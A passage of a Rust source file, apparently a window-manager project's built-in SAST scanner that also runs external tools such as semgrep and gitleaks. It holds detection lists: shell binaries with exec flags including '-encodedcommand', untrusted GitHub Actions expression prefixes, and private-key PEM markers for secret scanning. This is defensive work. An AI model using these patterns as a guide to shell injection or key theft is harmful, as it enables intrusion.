//! Built-in zero-dependency SAST scanner and external SAST tool orchestrator (`cargo xtask security`).

use std::collections::BTreeSet;
use std::env;
use std::fs::{self, File};
use std::io::Read;
use std::path::{Path, PathBuf};
use std::process::Command;

use crate::{Token, TokenKind, collect_rs_files, count_brackets_outside_strings, tokenize_rust};

const MAX_SECRET_SCAN_BYTES: u64 = 2 * 1024 * 1024;
const BINARY_SNIFF_BYTES: usize = 8 * 1024;

const REQUIRED_SEMGREP_RULE_IDS: &[&str] = &[
    "aerospace.rust.macos-fork",
    "aerospace.rust.journal-path-log",
    "aerospace.rust.command-shell-injection",
    "aerospace.rust.banned-windows-apis",
    "aerospace.rust.banned-macos-apis",
    "aerospace.rust.unsafe-transmute",
    "aerospace.rust.tmpdir-daemon-state",
    "aerospace.rust.macos-unsafe-open",
    "aerospace.rust.macos-codesign-deep",
    "aerospace.rust.macos-unsafe-tccutil",
    "aerospace.rust.macos-notary-password-cli",
    "aerospace.rust.macos-global-key-monitor",
    "aerospace.rust.objc-method-missing-catch-unwind",
    "aerospace.rust.tokio-mpsc-subscriber",
    "aerospace.rust.libc-fchmod-socket",
    "aerospace.rust.wayland-proc-exe-auth",
    "aerospace.rust.plasma-tray-role",
    "aerospace.rust.kglobalaccel-owner-sender",
    "aerospace.rust.kde-unsafe-kglobalaccel-flags",
    "aerospace.js.bridge-eval-and-banned-gnome-apis",
    "aerospace.js.gnome-unbounded-readline",
    "aerospace.json.gnome-unlock-dialog",
    "aerospace.qml.kwin-banned-api",
    "aerospace.qml.kwin-plasma5-api",
    "aerospace.bridge.tmpdir-path",
    "aerospace.actions.untrusted-expression-in-run",
    "aerospace.actions.macos-codesign-deep",
    "aerospace.actions.macos-notary-password-cli",
];

const BANNED_RUST_IDENTIFIERS: &[(&str, &str)] = &[
    (
        "BeginDeferWindowPos",
        "banned Windows API (cross-process tiling stall; AGENTS.md §4)",
    ),
    (
        "CreateProcessWithTokenW",
        "banned Windows API (fails ERROR_PRIVILEGE_NOT_HELD under uiAccess; use PROC_THREAD_ATTRIBUTE_PARENT_PROCESS; AGENTS.md §4)",
    ),
    (
        "CreateProcessAsUserW",
        "banned Windows API (fails ERROR_PRIVILEGE_NOT_HELD under uiAccess; AGENTS.md §4)",
    ),
    (
        "SetWindowCompositionAttribute",
        "banned Windows API (fails E_ACCESSDENIED cross-process; use IApplicationView::SetCloak; TDD.md §9.4)",
    ),
    (
        "HWND_MESSAGE",
        "banned Windows API (drops broadcast messages; use hidden WS_OVERLAPPEDWINDOW; AGENTS.md §4)",
    ),
    (
        "SWP_NOSENDCHANGING",
        "banned Windows flag (breaks app min-size invariants; AGENTS.md §4)",
    ),
    (
        "ScreenCaptureKit",
        "banned macOS framework (triggers Sequoia Screen Recording nag; AGENTS.md §4)",
    ),
    (
        "kCGWindowName",
        "banned macOS CGWindowList key (triggers Sequoia Screen Recording nag; AGENTS.md §4)",
    ),
    (
        "kCGWindowOwnerName",
        "banned macOS CGWindowList key (triggers Sequoia Screen Recording nag; AGENTS.md §4)",
    ),
    (
        "AXManualAccessibility",
        "banned macOS AX attribute (hurts Electron/Chromium perf; AGENTS.md §4)",
    ),
    (
        "pressedMouseButtons",
        "banned macOS API off-main (use CGEventSourceButtonState; AGENTS.md §4)",
    ),
    (
        "_CS_DARWIN_USER_TEMP_DIR",
        "banned macOS temp path (72h dirhelper purge; use ~/.local/state/aerogrid or _CS_DARWIN_USER_CACHE_DIR; AGENTS.md §4)",
    ),
];

const BANNED_RUST_STRING_LITERALS: &[(&str, &str)] = &[
    (
        "AXManualAccessibility",
        "banned macOS private AX attribute string (hurts Electron/Chromium perf; AGENTS.md §4)",
    ),
    (
        "ScreenCaptureKit",
        "banned macOS ScreenCaptureKit framework reference (triggers Sequoia Screen Recording nag; AGENTS.md §4)",
    ),
    (
        "HIToolbox",
        "banned direct HIToolbox framework link (link Carbon instead; AGENTS.md §4)",
    ),
    (
        "_CS_DARWIN_USER_TEMP_DIR",
        "banned macOS temp path constant (72h dirhelper purge; AGENTS.md §4)",
    ),
];

const SHELL_BASENAMES: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "ash",
    "ksh",
    "cmd",
    "cmd.exe",
    "powershell",
    "powershell.exe",
    "pwsh",
    "pwsh.exe",
];

const SHELL_EXEC_FLAGS: &[&str] = &["-c", "/c", "-command", "-encodedcommand"];

const UNTRUSTED_GHA_PREFIXES: &[&str] = &[
    "github.head_ref",
    "github.event.issue.",
    "github.event.pull_request.",
    "github.event.comment.",
    "github.event.review.",
    "github.event.review_comment.",
    "github.event.discussion.",
    "github.event.head_commit.",
    "github.event.commits",
    "github.event.pages",
    "github.event.workflow_run.",
    "github.event.inputs.",
    "inputs.",
];

const PEM_BEGIN_MARKER: &str = concat!("-----", "BEGIN ");
const PEM_END_MARKER: &str = concat!("PRIVATE ", "KEY-----");
const PEM_END_BLOCK_MARKER: &str = concat!("PRIVATE ", "KEY BLOCK-----");

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SastFinding {
    pub rule_id: &'static str,
    pub path: PathBuf,
    pub line: usize,
    pub message: String,
}

impl SastFinding {
    pub fn format_line(&self) -> String {
        format!(
            "[{}] {}:{}: {}",
            self.rule_id,
            self.path.display(),
            self.line,
            self.message
        )
    }
}

pub fn run_builtin_sast(workspace_root: &Path) -> Result<(), String> {
    let mut findings = Vec::new();
    findings.extend(verify_semgrep_ruleset_present(workspace_root));
    findings.extend(scan_workspace_rust_security(workspace_root));
    findings.extend(scan_workspace_bridges(workspace_root));
    findings.extend(scan_workspace_workflows(workspace_root));
    findings.extend(scan_workspace_secrets(workspace_root));

    if findings.is_empty() {
        println!(
            "sast (built-in): OK (checked Rust hard-bans, FFI unwind boundaries, bridges, GitHub workflows, secrets, and .semgrep/ ruleset)"
        );
        Ok(())
    } else {
        let mut msg = String::from("SAST security findings detected:\n");
        for finding in findings {
            msg.push_str("  - ");
            msg.push_str(&finding.format_line());
            msg.push('\n');
        }
        Err(msg)
    }
}

pub fn run_security_suite(workspace_root: &Path, strict_tools: bool) -> Result<(), String> {
    run_builtin_sast(workspace_root)?;

    let cargo = env::var("CARGO").unwrap_or_else(|_| "cargo".to_owned());
    let mut failures = Vec::new();

    // 1. Supply-chain advisory/license/ban SAST (`cargo-deny`)
    run_optional_tool(
        "cargo-deny",
        &cargo,
        &["deny", "--locked", "check"],
        workspace_root,
        strict_tools,
        &mut failures,
    );

    // 2. RustSec advisory audit (`cargo-audit`)
    run_optional_tool(
        "cargo-audit",
        &cargo,
        &["audit"],
        workspace_root,
        strict_tools,
        &mut failures,
    );

    // 3. Semantic SAST (`opengrep` preferred, falls back to `semgrep`), aligned with CI `--strict`
    let ruleset = workspace_root
        .join(".semgrep")
        .join("aerospace-security.yml");
    let ruleset_str = ruleset.to_string_lossy().into_owned();
    if command_exists("opengrep") {
        run_external_checked(
            "opengrep",
            "opengrep",
            &["scan", "--config", &ruleset_str, "--strict", "--error", "."],
            workspace_root,
            &mut failures,
        );
    } else if command_exists("semgrep") {
        run_external_checked(
            "semgrep",
            "semgrep",
            &["scan", "--config", &ruleset_str, "--strict", "--error", "."],
            workspace_root,
            &mut failures,
        );
    } else if strict_tools {
        failures.push(
            "required tool `opengrep` (or `semgrep`) not found in PATH (--strict-tools)".to_owned(),
        );
    } else {
        println!(
            "sast (opengrep/semgrep): SKIPPED (not installed locally; enforced in CI security.yml)"
        );
    }

    // 4. Secret scanner (`gitleaks`) with `.gitleaks.toml` excluding `target/` & `node_modules/`
    let gitleaks_cfg = workspace_root.join(".gitleaks.toml");
    let gitleaks_cfg_str = gitleaks_cfg.to_string_lossy().into_owned();
    run_optional_tool(
        "gitleaks",
        "gitleaks",
        &[
            "dir",
            "--no-banner",
            "--redact",
            "--config",
            &gitleaks_cfg_str,
            ".",
        ],
        workspace_root,
        strict_tools,
        &mut failures,
    );

    // 5. GitHub Actions SAST (`zizmor`), aligned with CI `--persona pedantic`
    run_optional_tool(
        "zizmor",
        "zizmor",
        &["--persona", "pedantic", ".github/workflows"],
        workspace_root,
        strict_tools,
        &mut failures,
    );

    if failures.is_empty() {
        Ok(())
    } else {
        let mut msg = String::from("security scan failed:\n");
        for fail in failures {
            msg.push_str("  - ");
            msg.push_str(&fail);
            msg.push('\n');
        }
        Err(msg)
    }
}

fn run_optional_tool(
    binary_probe: &str,
    program: &str,
    args: &[&str],
    cwd: &Path,
    strict_tools: bool,
    failures: &mut Vec<String>,
) {
    if command_exists(binary_probe) {
        run_external_checked(binary_probe, program, args, cwd, failures);
    } else if strict_tools {
        failures.push(format!(
            "required tool `{binary_probe}` not found in PATH (--strict-tools)"
        ));
    } else {
        println!("sast ({binary_probe}): SKIPPED (not installed locally; enforced in CI)");
    }
}

fn run_external_checked(
    label: &str,
    program: &str,
    args: &[&str],
    cwd: &Path,
    failures: &mut Vec<String>,
) {
    eprintln!("==> {program} {}", args.join(" "));
    match Command::new(program).args(args).current_dir(cwd).status() {
        Ok(status) if status.success() => {
            println!("sast ({label}): OK");
        }
        Ok(status) => {
            failures.push(format!(
                "`{program} {}` failed with {status}",
                args.join(" ")
            ));
        }
        Err(err) => {
            failures.push(format!("failed to execute `{program}`: {err}"));
        }
    }
}

fn command_exists(name: &str) -> bool {
    let Some(path_var) = env::var_os("PATH") else {
        return false;
    };
    for dir in env::split_paths(&path_var) {
        if is_executable_in_dir(&dir, name) {
            return true;
        }
    }
    false
}

#[cfg(unix)]
fn is_executable_in_dir(dir: &Path, name: &str) -> bool {
    use std::os::unix::fs::PermissionsExt;

    let candidate = dir.join(name);
    fs::metadata(&candidate)
        .is_ok_and(|meta| meta.is_file() && (meta.permissions().mode() & 0o111 != 0))
}

#[cfg(windows)]
fn is_executable_in_dir(dir: &Path, name: &str) -> bool {
    let pathext = env::var("PATHEXT").unwrap_or_else(|_| ".EXE;.CMD;.BAT;.COM".to_owned());
    for ext in pathext.split(';').filter(|e| !e.is_empty()) {
        let candidate = dir.join(format!("{name}{ext}"));
        if fs::metadata(&candidate).is_ok_and(|meta| meta.is_file()) {
            return true;
        }
    }
    false
}

#[cfg(not(any(unix, windows)))]
fn is_executable_in_dir(dir: &Path, name: &str) -> bool {
    dir.join(name).is_file()
}

pub fn verify_semgrep_ruleset_content(path: &Path, content: &str) -> Vec<SastFinding> {
    let active_ids: BTreeSet<&str> = content
        .lines()
        .filter_map(|line| {
            let trimmed = line.trim();
            if trimmed.starts_with('#') {
                return None;
            }
            let after_id = trimmed
                .strip_prefix("- id:")
                .or_else(|| trimmed.strip_prefix("id:"))?;
            let id = after_id
                .split('#')
                .next()
                .unwrap_or("")
                .trim()
                .trim_matches('"')
                .trim_matches('\'');
            (!id.is_empty()).then_some(id)
        })
        .collect();

    let mut findings = Vec::new();
    for &required_id in REQUIRED_SEMGREP_RULE_IDS {
        if !active_ids.contains(required_id) {
            findings.push(SastFinding {
                rule_id: "sast.ruleset-incomplete",
                path: path.to_path_buf(),
                line: 1,
                message: format!("required active SAST rule `{required_id}` is missing"),
            });
        }
    }
    findings
}

fn verify_semgrep_ruleset_present(workspace_root: &Path) -> Vec<SastFinding> {
    let ruleset = workspace_root
        .join(".semgrep")
        .join("aerospace-security.yml");
    let Ok(content) = fs::read_to_string(&ruleset) else {
        return vec![SastFinding {
            rule_id: "sast.ruleset-missing",
            path: ruleset,
            line: 1,
            message: "missing custom SAST ruleset `.semgrep/aerospace-security.yml`".to_owned(),
        }];
    };
    verify_semgrep_ruleset_content(&ruleset, &content)
}

fn scan_workspace_rust_security(workspace_root: &Path) -> Vec<SastFinding> {
    let crates_dir = workspace_root.join("crates");
    let xtask_src_dir = workspace_root.join("xtask").join("src");
    let mut files = Vec::new();
    collect_rs_files(&crates_dir, &mut files);
    if xtask_src_dir.is_dir() {
        collect_rs_files(&xtask_src_dir, &mut files);
    }
    files.sort();

    let mut findings = Vec::new();
    for file in files {
        let rel = file
            .strip_prefix(workspace_root)
            .unwrap_or(&file)
            .to_path_buf();
        let rel_norm = rel.to_string_lossy().replace('\\', "/");
        if rel_norm == "xtask/src/sast.rs" {
            continue;
        }
        let Ok(source) = fs::read_to_string(&file) else {
            continue;
        };
        findings.extend(scan_rust_source(&rel, &source));
    }
    findings
}

pub fn scan_rust_source(rel_path: &Path, source: &str) -> Vec<SastFinding> {
    let lines: Vec<&str> = source.lines().collect();
    let tokens = tokenize_rust(source);
    let mut findings = Vec::new();
    let rel_str = rel_path.to_string_lossy().replace('\\', "/");

    let ctx = RustScanCtx {
        rel_path,
        lines: &lines,
        tokens: &tokens,
        is_prod_file: rel_str.contains("/src/") || rel_str.ends_with("/build.rs"),
        forbids_tmpdir: rel_str.starts_with("crates/aero-ipc/src/")
            || rel_str.starts_with("crates/aero-daemon/src/")
            || rel_str.starts_with("crates/aero-watchdog/src/")
            || rel_str.starts_with("crates/aero-cli/src/")
            || rel_str.starts_with("crates/aero-backend-macos/src/")
            || rel_str.starts_with("crates/aero-backend-linux-common/src/")
            || rel_str.starts_with("crates/aero-backend-linux-x11/src/")
            || rel_str.starts_with("crates/aero-backend-linux-wayland/src/")
            || rel_str.starts_with("crates/aero-backend-windows/src/"),
        is_ipc_src: rel_str.starts_with("crates/aero-ipc/src/"),
        is_wayland_src: rel_str.starts_with("crates/aero-backend-linux-wayland/src/")
            || rel_str.starts_with("crates/aero-backend-linux-common/src/"),
        test_ranges: collect_cfg_test_token_ranges(&tokens),
        command_aliases: collect_command_aliases(&tokens),
        event_mask_aliases: collect_type_aliases(&tokens, "NSEventMask"),
    };

    for (idx, tok) in tokens.iter().enumerate() {
        if rel_str == "crates/aero-backend-linux-wayland/src/kglobalaccel.rs"
            && !ctx.is_in_test_code(idx)
            && tok.text == "if"
            && let Some(end) = tokens[idx..].iter().position(|t| t.text == "{")
        {
            // The match rule and the later shortcut check do not authenticate raw owner changes.
            let compares = |field: &str, value: &str| {
                tokens[idx..idx + end].windows(7).any(|window| {
                    window
                        .iter()
                        .map(|t| t.text.as_str())
                        .eq([field, "=", "=", "Some", "(", value, ")"])
                })
            };
            if compares("member", "NameOwnerChanged") && !compares("sender", "org.freedesktop.DBus")
            {
                findings.push(SastFinding {
                    rule_id: "sast.rust.kglobalaccel-owner-sender",
                    path: rel_path.to_path_buf(),
                    line: tok.line,
                    message: "require the D-Bus daemon sender before accepting NameOwnerChanged"
                        .into(),
                });
            }
        }
        if rel_str == "crates/aero-backend-linux-wayland/src/sni_tray.rs"
            && tok.text == "fn"
            && tokens
                .get(idx + 1)
                .is_some_and(|name| matches!(name.text.as_str(), "activate" | "event"))
            && let Some(body) = find_fn_body_tokens(&tokens, idx)
        {
            let before_dispatch = body
                .iter()
                .position(|t| t.text == "event_sink")
                .unwrap_or(body.len());
            if !body[..before_dispatch]
                .iter()
                .any(|t| t.text == "authorize_plasma")
            {
                findings.push(SastFinding {
                    rule_id: "sast.rust.plasma-tray-role",
                    path: rel_path.to_path_buf(),
                    line: tok.line,
                    message: "require Plasma role authorization before tray dispatch".into(),
                });
            }
        }
        if rel_str.starts_with("crates/aero-daemon/src/")
            && !ctx.is_in_test_code(idx)
            && matches!(tok.text.as_str(), "eprintln" | "println" | "format")
            && tokens.get(idx + 1).is_some_and(|t| t.text == "!")
            && tokens.get(idx + 2).is_some_and(|t| t.text == "(")
            && tokens.get(idx + 3).is_some_and(|t| {
                let message = t.text.to_ascii_lowercase();
                if tok.text == "format" {
                    message.starts_with("recover-only:")
                } else {
                    message.contains("journal") || message.contains("wal")
                }
            })
            && call_args_contain_ident(&tokens, idx + 2, "display")
        {
            findings.push(SastFinding {
                rule_id: "sast.rust.journal-path-log",
                path: rel_path.to_path_buf(),
                line: tok.line,
                message: "omit private filesystem paths from recovery logs".to_owned(),
            });
        }
        check_banned_rust_token(&ctx, idx, tok, &mut findings);
        check_rust_security_patterns(&ctx, idx, tok, &mut findings);
    }

    findings
}

#[allow(clippy::struct_excessive_bools)]
struct RustScanCtx<'a> {
    rel_path: &'a Path,
    lines: &'a [&'a str],
    tokens: &'a [Token],
    is_prod_file: bool,
    forbids_tmpdir: bool,
    is_ipc_src: bool,
    is_wayland_src: bool,
    test_ranges: Vec<(usize, usize)>,
    command_aliases: BTreeSet<String>,
    event_mask_aliases: BTreeSet<String>,
}

impl RustScanCtx<'_> {
    fn is_in_test_code(&self, tok_idx: usize) -> bool {
        self.test_ranges
            .iter()
            .any(|&(start, end)| tok_idx >= start && tok_idx <= end)
    }
}

fn check_banned_rust_token(
    ctx: &RustScanCtx<'_>,
    idx: usize,
    tok: &Token,
    findings: &mut Vec<SastFinding>,
) {
    if tok.kind == TokenKind::Ident {
        for &(banned, reason) in BANNED_RUST_IDENTIFIERS {
            if tok.text == banned {
                findings.push(SastFinding {
                    rule_id: "sast.rust.banned-api",
                    path: ctx.rel_path.to_path_buf(),
                    line: tok.line,
                    message: format!("banned identifier `{banned}`: {reason}"),
                });
            }
        }

        if tok.text == "NSScreen"
            && ctx.tokens.get(idx + 1).is_some_and(|t| t.text == "::")
            && ctx.tokens.get(idx + 2).is_some_and(|t| {
                t.kind == TokenKind::Ident && matches!(t.text.as_str(), "main" | "mainScreen")
            })
        {
            findings.push(SastFinding {
                rule_id: "sast.rust.banned-macos-nsscreen-main",
                path: ctx.rel_path.to_path_buf(),
                line: tok.line,
                message:
                    "banned macOS API `NSScreen::main` / `NSScreen::mainScreen` (AGENTS.md §4)"
                        .to_owned(),
            });
        }

        if matches!(tok.text.as_str(), "transmute" | "transmute_copy")
            && !has_sast_allow(ctx.lines, tok.line, "transmute")
        {
            findings.push(SastFinding {
                rule_id: "sast.rust.transmute",
                path: ctx.rel_path.to_path_buf(),
                line: tok.line,
                message: "avoid `transmute`/`transmute_copy` (prefer safe conversions, or justify with `// SAST-ALLOW(transmute): <reason>`)".to_owned(),
            });
        }
    } else if tok.kind == TokenKind::StringLit && ctx.is_prod_file && !ctx.is_in_test_code(idx) {
        for &(needle, reason) in BANNED_RUST_STRING_LITERALS {
            if tok.text == needle || tok.text.contains(&format!("framework={needle}")) {
                findings.push(SastFinding {
                    rule_id: "sast.rust.banned-macos-literal",
                    path: ctx.rel_path.to_path_buf(),
                    line: tok.line,
                    message: format!("banned macOS string literal `{needle}`: {reason}"),
                });
            }
        }
    }
}

#[allow(clippy::too_many_lines)]
fn check_rust_security_patterns(
    ctx: &RustScanCtx<'_>,
    idx: usize,
    tok: &Token,
    findings: &mut Vec<SastFinding>,
) {
    let in_prod_code = ctx.is_prod_file && !ctx.is_in_test_code(idx);

    if in_prod_code
        && (ctx.rel_path.starts_with("crates/aero-backend-macos/src")
            || ctx.rel_path.starts_with("crates/aero-daemon/src"))
        && tok.kind == TokenKind::Ident
        && matches!(tok.text.as_str(), "fork" | "pre_exec" | "before_exec")
        && ctx.tokens.get(idx + 1).is_some_and(|next| next.text == "(")
    {
        findings.push(SastFinding {
            rule_id: "sast.rust.macos-fork",
            path: ctx.rel_path.to_path_buf(),
            line: tok.line,
            message:
                "Use spawn attributes instead of fork hooks after Cocoa initialization (#56, #196)"
                    .to_owned(),
        });
    }

    if ctx.forbids_tmpdir
        && in_prod_code
        && ((tok.kind == TokenKind::Ident && tok.text == "temp_dir")
            || (tok.kind == TokenKind::StringLit && tok.text == "TMPDIR"))
        && !has_sast_allow(ctx.lines, tok.line, "temp-dir")
    {
        findings.push(SastFinding {
            rule_id: "sast.rust.tmpdir-state",
            path: ctx.rel_path.to_path_buf(),
            line: tok.line,
            message: "never place daemon/IPC/macOS sockets or WAL in `temp_dir()` / `$TMPDIR` (72h macOS dirhelper deletion; AGENTS.md §4)".to_owned(),
        });
    }

    if ctx.is_wayland_src
        && in_prod_code
        && tok.kind == TokenKind::StringLit
        && !has_sast_allow(ctx.lines, tok.line, "wayland-proc-exe")
    {
        let inline_proc_auth = tok.text.contains("/proc/")
            && (tok.text.contains("/exe")
                || tok.text.contains("/cmdline")
                || tok.text.contains("/comm"));
        let joined_proc_auth = (tok.text == "/proc" || tok.text == "/proc/")
            && ctx.tokens[(idx + 1)..(idx + 16).min(ctx.tokens.len())]
                .iter()
                .any(|t| {
                    t.kind == TokenKind::StringLit
                        && matches!(t.text.as_str(), "exe" | "cmdline" | "comm")
                });
        if inline_proc_auth || joined_proc_auth {
            findings.push(SastFinding {
                rule_id: "sast.rust.wayland-proc-exe-auth",
                path: ctx.rel_path.to_path_buf(),
                line: tok.line,
                message: "never authenticate Wayland bridges via `/proc/<pid>/{exe,cmdline,comm}` (breaks NixOS wrappers; use D-Bus `GetConnectionUnixProcessID`; AGENTS.md §4)".to_owned(),
            });
        }
    }

    // Catch unsafe `0x4` `KGlobalAccel` flag both inline inside `setShortcutKeys(...)` calls AND
    // via `const`/`static`/`let` `KGLOBALACCEL_FLAGS* = 0x4` constant indirection (`R1-H7`).
    if ctx.is_wayland_src
        && in_prod_code
        && tok.kind == TokenKind::Ident
        && tok.text.contains("KGLOBALACCEL_FLAGS")
        && idx > 0
        && matches!(
            ctx.tokens[idx - 1].text.as_str(),
            "const" | "static" | "let" | "mut"
        )
        && !has_sast_allow(ctx.lines, tok.line, "kde-kglobalaccel-flags")
    {
        let stmt_end = ctx.tokens[idx..]
            .iter()
            .position(|t| t.text == ";")
            .map_or(ctx.tokens.len(), |off| idx + off);
        let slice = &ctx.tokens[idx..stmt_end];
        let assigned_4 = (1..slice.len().saturating_sub(1)).any(|k| {
            slice[k].text == "="
                && !matches!(slice[k - 1].text.as_str(), "=" | "!" | "<" | ">")
                && slice[k + 1].kind == TokenKind::NumberLit
                && parse_rust_int_literal(&slice[k + 1].text) == Some(4)
        });
        if assigned_4 {
            findings.push(SastFinding {
                rule_id: "sast.rust.kde-unsafe-kglobalaccel-flags",
                path: ctx.rel_path.to_path_buf(),
                line: tok.line,
                message: "never define `KGLOBALACCEL_FLAGS*` as `0x4` without `SetPresent (0x2)` (always pass `0x6` + 4-int sequence to avoid KDE Bug #524700 SIGABRT; AGENTS.md §4)".to_owned(),
            });
        }
    }

    if ctx.is_wayland_src
        && in_prod_code
        && tok.kind == TokenKind::StringLit
        && tok.text == "setShortcutKeys"
        && !has_sast_allow(ctx.lines, tok.line, "kde-kglobalaccel-flags")
    {
        // Scope strictly to the enclosing `.call("setShortcutKeys", ...)` argument list so
        // nearby `seq.len() == 4` checks after the call never false-positive (`R1-H7`)!
        let call_end = if idx > 0 && ctx.tokens[idx - 1].text == "(" {
            find_matching_delim(ctx.tokens, idx, "(", ")")
                .unwrap_or((idx + 24).min(ctx.tokens.len()))
        } else {
            (idx + 24).min(ctx.tokens.len())
        };
        let has_raw_0x4 = ctx.tokens[idx..call_end]
            .iter()
            .enumerate()
            .any(|(off, t)| {
                if t.kind != TokenKind::NumberLit {
                    return false;
                }
                let prev_is_semi = off > 0 && ctx.tokens[idx + off - 1].text == ";";
                !prev_is_semi && parse_rust_int_literal(&t.text) == Some(4)
            });
        if has_raw_0x4 {
            findings.push(SastFinding {
                rule_id: "sast.rust.kde-unsafe-kglobalaccel-flags",
                path: ctx.rel_path.to_path_buf(),
                line: tok.line,
                message: "never pass flag `0x4` without `SetPresent (0x2)` to `KGlobalAccel.setShortcutKeys` (always pass `0x6` + 4-int sequence to avoid KDE Bug #524700 SIGABRT; AGENTS.md §4)".to_owned(),
            });
        }
    }

    if ctx.is_ipc_src
        && in_prod_code
        && tok.kind == TokenKind::Ident
        && tok.text == "mpsc"
        && !has_sast_allow(ctx.lines, tok.line, "tokio-mpsc")
    {
        findings.push(SastFinding {
            rule_id: "sast.rust.tokio-mpsc-subscriber",
            path: ctx.rel_path.to_path_buf(),
            line: tok.line,
            message: "do not use `mpsc` in `aero-ipc` for drop-oldest subscriber queues (use RingBuf + Notify; AGENTS.md §4)".to_owned(),
        });
    }

    if in_prod_code
        && tok.kind == TokenKind::Ident
        && tok.text == "fchmod"
        && ctx.tokens.get(idx + 1).is_some_and(|t| t.text == "(")
        && !has_sast_allow(ctx.lines, tok.line, "libc-fchmod")
    {
        findings.push(SastFinding {
            rule_id: "sast.rust.libc-fchmod",
            path: ctx.rel_path.to_path_buf(),
            line: tok.line,
            message: "avoid `libc::fchmod` on sockets (returns EINVAL on macOS; use `fchmodat` on verified dir_fd; TDD.md §5.2)".to_owned(),
        });
    }

    if in_prod_code
        && tok.kind == TokenKind::Ident
        && matches!(tok.text.as_str(), "open" | "openat")
        && idx >= 2
        && ctx.tokens.get(idx - 1).is_some_and(|t| t.text == "::")
        && ctx.tokens.get(idx - 2).is_some_and(|t| t.text == "libc")
        && ctx.tokens.get(idx + 1).is_some_and(|t| t.text == "(")
        && !call_args_contain_ident(ctx.tokens, idx + 1, "O_CLOEXEC")
        && !has_sast_allow(ctx.lines, tok.line, "libc-open-cloexec")
    {
        findings.push(SastFinding {
            rule_id: "sast.rust.libc-open-cloexec",
            path: ctx.rel_path.to_path_buf(),
            line: tok.line,
            message: "every `libc::open`/`libc::openat` call MUST include `O_CLOEXEC` to prevent FD leaks into child processes (AGENTS.md §4)".to_owned(),
        });
    }

    if in_prod_code
        && tok.kind == TokenKind::Ident
        && ctx.command_aliases.contains(&tok.text)
        && ctx.tokens.get(idx + 1).is_some_and(|t| t.text == "::")
        && ctx
            .tokens
            .get(idx + 2)
            .is_some_and(|t| t.kind == TokenKind::Ident && t.text == "new")
        && ctx.tokens.get(idx + 3).is_some_and(|t| t.text == "(")
        && is_suspicious_shell_command(ctx.tokens, idx + 4)
        && !has_sast_allow(ctx.lines, tok.line, "shell-exec")
    {
        findings.push(SastFinding {
            rule_id: "sast.rust.shell-spawn",
            path: ctx.rel_path.to_path_buf(),
            line: tok.line,
            message: "spawning OS shell via `Command::new(...)` requires audited `// SAST-ALLOW(shell-exec): <reason>` and env-var parameter passing (AGENTS.md §4)".to_owned(),
        });
    }

    if in_prod_code
        && tok.kind == TokenKind::Ident
        && ctx.command_aliases.contains(&tok.text)
        && ctx.tokens.get(idx + 1).is_some_and(|t| t.text == "::")
        && ctx
            .tokens
            .get(idx + 2)
            .is_some_and(|t| t.kind == TokenKind::Ident && t.text == "new")
        && ctx.tokens.get(idx + 3).is_some_and(|t| t.text == "(")
        && !has_sast_allow(ctx.lines, tok.line, "macos-open")
    {
        check_macos_open_command(ctx, idx + 4, tok.line, findings);
    }

    if in_prod_code {
        check_macos_codesign_deep_rust(ctx, idx, tok, findings);
        check_macos_tccutil_rust(ctx, idx, tok, findings);
        check_macos_notary_password_rust(ctx, idx, tok, findings);
        check_macos_global_key_monitor_rust(ctx, idx, tok, findings);
        check_objc_method_catch_unwind(ctx, idx, tok, findings);
    }

    check_extern_fn_catch_unwind(ctx, idx, tok, findings);
}

fn check_macos_global_key_monitor_rust(
    ctx: &RustScanCtx<'_>,
    idx: usize,
    tok: &Token,
    findings: &mut Vec<SastFinding>,
) {
    if tok.kind != TokenKind::Ident
        || has_sast_allow(ctx.lines, tok.line, "macos-global-key-monitor")
    {
        return;
    }

    // 1. Deprecated AppKit key-mask constants & CoreGraphics event tap C entry point.
    if matches!(
        tok.text.as_str(),
        "NSAnyEventMask"
            | "NSKeyDownMask"
            | "NSKeyUpMask"
            | "NSFlagsChangedMask"
            | "CGEventTapCreate"
    ) {
        findings.push(SastFinding {
            rule_id: "sast.rust.macos-global-key-monitor",
            path: ctx.rel_path.to_path_buf(),
            line: tok.line,
            message: format!(
                "never install global keyboard monitors or event taps (`{}`); use Carbon `RegisterEventHotKey` (TDD.md §7.3.1)",
                tok.text
            ),
        });
        return;
    }

    // 2. `CGEvent::tap_create(...)`.
    if tok.text == "CGEvent"
        && ctx.tokens.get(idx + 1).is_some_and(|t| t.text == "::")
        && ctx
            .tokens
            .get(idx + 2)
            .is_some_and(|t| t.kind == TokenKind::Ident && t.text == "tap_create")
    {
        findings.push(SastFinding {
            rule_id: "sast.rust.macos-global-key-monitor",
            path: ctx.rel_path.to_path_buf(),
            line: tok.line,
            message: "never install `CGEvent::tap_create` global event taps (triggers Input Monitoring TCC; TDD.md §7.3.1)".to_owned(),
        });
        return;
    }

    // 3. `NSEventMask` (or `use ...::NSEventMask as Alias`) key/wildcard/raw-bit constructors.
    if ctx.event_mask_aliases.contains(&tok.text) {
        let is_banned_assoc = ctx.tokens.get(idx + 1).is_some_and(|t| t.text == "::")
            && ctx.tokens.get(idx + 2).is_some_and(|t| {
                t.kind == TokenKind::Ident
                    && matches!(
                        t.text.as_str(),
                        "KeyDown"
                            | "KeyUp"
                            | "FlagsChanged"
                            | "Any"
                            | "all"
                            | "from_bits"
                            | "from_bits_retain"
                            | "from_bits_truncate"
                    )
            });
        let is_raw_tuple_ctor = ctx.tokens.get(idx + 1).is_some_and(|t| t.text == "(");
        if is_banned_assoc || is_raw_tuple_ctor {
            findings.push(SastFinding {
                rule_id: "sast.rust.macos-global-key-monitor",
                path: ctx.rel_path.to_path_buf(),
                line: tok.line,
                message: "never install global keyboard/wildcard/raw-bit `NSEventMask` monitors; use Carbon `RegisterEventHotKey` (TDD.md §7.3.1)".to_owned(),
            });
        }
    }
}

fn check_macos_tccutil_rust(
    ctx: &RustScanCtx<'_>,
    idx: usize,
    tok: &Token,
    findings: &mut Vec<SastFinding>,
) {
    if tok.kind != TokenKind::StringLit
        || !matches!(tok.text.as_str(), "tccutil" | "/usr/bin/tccutil")
        || has_sast_allow(ctx.lines, tok.line, "macos-tccutil")
    {
        return;
    }
    if tok.text == "tccutil" {
        findings.push(SastFinding {
            rule_id: "sast.rust.macos-unsafe-tccutil",
            path: ctx.rel_path.to_path_buf(),
            line: tok.line,
            message: "never invoke bare `tccutil` (PATH-hijackable; use `/usr/bin/tccutil reset Accessibility <allowlisted_bundle_id>`)".to_owned(),
        });
        return;
    }

    let (in_arg_call, arg_count, string_args) = collect_command_args_for_literal(ctx, idx);
    if !in_arg_call {
        return;
